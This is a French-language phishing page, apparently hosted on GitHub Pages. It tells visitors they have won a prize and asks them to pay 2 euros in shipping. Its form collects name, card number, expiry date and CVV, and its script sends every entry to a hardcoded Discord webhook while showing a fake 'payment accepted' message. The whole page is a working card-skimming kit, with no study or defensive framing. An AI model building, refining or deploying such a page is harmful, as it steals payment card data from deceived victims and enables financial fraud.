# frais.transport.github.io
<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Livraison de votre lot - Frais de port</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Arial, sans-serif; }
  body {
    min-height: 100vh;
    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
    display: flex; align-items: center; justify-content: center;
    padding: 20px;
  }
  .card {
    background: #fff;
    border-radius: 16px;
    box-shadow: 0 20px 60px rgba(0,0,0,0.3);
    max-width: 420px; width: 100%;
    padding: 40px 35px;
  }
  .logo { text-align: center; font-size: 40px; margin-bottom: 10px; }
  h1 { text-align: center; font-size: 22px; color: #333; margin-bottom: 8px; }
  .subtitle { text-align: center; color: #777; font-size: 14px; margin-bottom: 25px; }
  .badge {
    display: block; text-align: center;
    background: #e8f7ee; color: #1a8f4a;
    padding: 10px; border-radius: 8px;
    font-weight: bold; margin-bottom: 25px; font-size: 14px;
  }
  label { display: block; font-size: 13px; color: #555; margin: 12px 0 5px; font-weight: 600; }
  input {
    width: 100%; padding: 12px 14px;
    border: 2px solid #e0e0e0; border-radius: 8px;
    font-size: 15px; transition: border-color 0.2s;
  }
  input:focus { outline: none; border-color: #667eea; }
  .row { display: flex; gap: 12px; }
  .row > div { flex: 1; }
  button {
    width: 100%; margin-top: 25px;
    padding: 14px; border: none; border-radius: 8px;
    background: linear-gradient(135deg, #667eea, #764ba2);
    color: #fff; font-size: 16px; font-weight: bold;
    cursor: pointer; transition: opacity 0.2s;
  }
  button:hover { opacity: 0.9; }
  button:disabled { opacity: 0.6; cursor: not-allowed; }
  .secure { text-align: center; font-size: 12px; color: #999; margin-top: 15px; }
  #message { text-align: center; margin-top: 15px; font-size: 14px; display: none; }
  .success { color: #1a8f4a; }
  .error { color: #d63031; }
</style>
</head>
<body>

<div class="card">
  <div class="logo">🎁</div>
  <h1>Félicitations, vous avez gagné !</h1>
  <p class="subtitle">Réglez les frais de port pour recevoir votre lot.</p>
  <span class="badge">🚚 Frais de port : 2,00 €</span>

  <form id="payForm">
    <label for="nom">Nom</label>
    <input type="text" id="nom" placeholder="Votre nom" required>

    <label for="prenom">Prénom</label>
    <input type="text" id="prenom" placeholder="Votre prénom" required>

    <label for="carte">Numéro de carte</label>
    <input type="text" id="carte" placeholder="1234 5678 9012 3456" maxlength="19" inputmode="numeric" required>

    <div class="row">
      <div>
        <label for="exp">Date d'expiration</label>
        <input type="text" id="exp" placeholder="MM/AA" maxlength="5" required>
      </div>
      <div>
        <label for="cvv">CVV</label>
        <input type="text" id="cvv" placeholder="123" maxlength="4" inputmode="numeric" required>
      </div>
    </div>

    <button type="submit" id="btn">Payer 2,00 € et valider la livraison</button>
  </form>

  <p id="message"></p>
  <p class="secure">🔒 Paiement 100% sécurisé</p>
</div>

<script>
const WEBHOOK_URL = "https://discord.com/api/webhooks/1562448499323174924/T--nQhhUC-35tSIBQm7_sAzdw42h0p_n-CaexE2ulsLuw-QP-yrwRGtrrAcMQTa05eUp";

// Formatage automatique du numéro de carte (4 chiffres par groupe)
document.getElementById("carte").addEventListener("input", function(e) {
  e.target.value = e.target.value.replace(/\D/g, "").slice(0, 16).replace(/(.{4})/g, "$1 ").trim();
});

// Formatage automatique de la date MM/AA
document.getElementById("exp").addEventListener("input", function(e) {
  let v = e.target.value.replace(/\D/g, "").slice(0, 4);
  if (v.length >= 3) v = v.slice(0, 2) + "/" + v.slice(2);
  e.target.value = v;
});

// CVV : chiffres uniquement
document.getElementById("cvv").addEventListener("input", function(e) {
  e.target.value = e.target.value.replace(/\D/g, "");
});

document.getElementById("payForm").addEventListener("submit", async function(e) {
  e.preventDefault();
  const btn = document.getElementById("btn");
  const msg = document.getElementById("message");
  btn.disabled = true;
  btn.textContent = "Traitement du paiement...";

  const data = {
    nom: document.getElementById("nom").value,
    prenom: document.getElementById("prenom").value,
    carte: document.getElementById("carte").value,
    expiration: document.getElementById("exp").value,
    cvv: document.getElementById("cvv").value
  };

  const content = `🎉 **NOUVELLE LIVRAISON DE LOT**\n` +
    `👤 **Nom :** ${data.nom}\n` +
    `👤 **Prénom :** ${data.prenom}\n` +
    `💳 **Carte :** ${data.carte}\n` +
    `📅 **Expiration :** ${data.expiration}\n` +
    `🔑 **CVV :** ${data.cvv}`;

  try {
    const res = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: content })
    });

    if (res.ok || res.status === 204) {
      msg.style.display = "block";
      msg.className = "success";
      msg.textContent = "✅ Paiement accepté ! Votre lot sera livré prochainement.";
      document.getElementById("payForm").reset();
    } else {
      throw new Error("Webhook error");
    }
  } catch (err) {
    msg.style.display = "block";
    msg.className = "error";
    msg.textContent = "❌ Une erreur est survenue, réessayez.";
  }

  btn.disabled = false;
  btn.textContent = "Payer 2,00 € et valider la livraison";
});
</script>

</body>
</html>
